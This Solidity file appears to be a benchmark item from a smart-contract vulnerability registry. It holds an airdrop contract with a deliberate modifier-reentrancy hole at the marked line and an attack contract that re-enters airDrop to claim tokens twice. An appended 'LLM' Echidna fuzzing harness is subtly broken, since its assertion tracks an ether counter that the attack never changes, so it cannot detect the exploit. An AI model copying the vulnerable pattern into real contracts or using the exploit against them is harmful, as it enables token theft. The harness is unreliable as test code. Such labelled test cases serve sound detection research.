/*
 * @source: https://github.com/SmartContractSecurity/SWC-registry/blob/master/test_cases/reentracy/modifier_reentrancy.sol
 * @author: - 
 * @vulnerable_at_lines: 15
 */

pragma solidity ^0.4.24;

contract ModifierEntrancy {
  mapping (address => uint) public tokenBalance;
  string constant name = "Nu Token";

  //If a contract has a zero balance and supports the token give them some token
  // <yes> <report> REENTRANCY
  function airDrop() hasNoBalance supportsToken  public{
    tokenBalance[msg.sender] += 20;
  }

  //Checks that the contract responds the way we want
  modifier supportsToken() {
    require(keccak256(abi.encodePacked("Nu Token")) == Bank(msg.sender).supportsToken());
    _;
  }
  //Checks that the caller has a zero balance
  modifier hasNoBalance {
      require(tokenBalance[msg.sender] == 0);
      _;
  }
}

contract Bank{
    function supportsToken() external pure returns(bytes32){
        return(keccak256(abi.encodePacked("Nu Token")));
    }
}

contract attack{ //An example of a contract that breaks the contract above.
    bool hasBeenCalled;
    function supportsToken() external returns(bytes32){
        if(!hasBeenCalled){
            hasBeenCalled = true;
            ModifierEntrancy(msg.sender).airDrop();
        }
        return(keccak256(abi.encodePacked("Nu Token")));
    }
    function call(address token) public{
        ModifierEntrancy(token).airDrop();
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.24;

contract EchidnaHarness {
    ModifierEntrancy public target;
    uint256 public tokensReceived;

    constructor() public payable {
        target = new ModifierEntrancy();
    }

    function testAttack() public {
        AttackContract attacker = new AttackContract(target);
        attacker.executeAttack(address(target));
        assert(tokensReceived <= 20); // An honest actor should not receive more than 20 tokens
    }

    function() public payable {
        tokensReceived += 20;
        if (tokensReceived < 40) {
            target.airDrop();
        }
    }
}

contract AttackContract {
    bool hasBeenCalled;
    ModifierEntrancy public target;

    constructor(ModifierEntrancy _target) public {
        target = _target;
    }

    function supportsToken() external returns(bytes32) {
        if (!hasBeenCalled) {
            hasBeenCalled = true;
            target.airDrop();
        }
        return keccak256(abi.encodePacked("Nu Token"));
    }

    function executeAttack(address token) public {
        ModifierEntrancy(token).airDrop();
    }
}
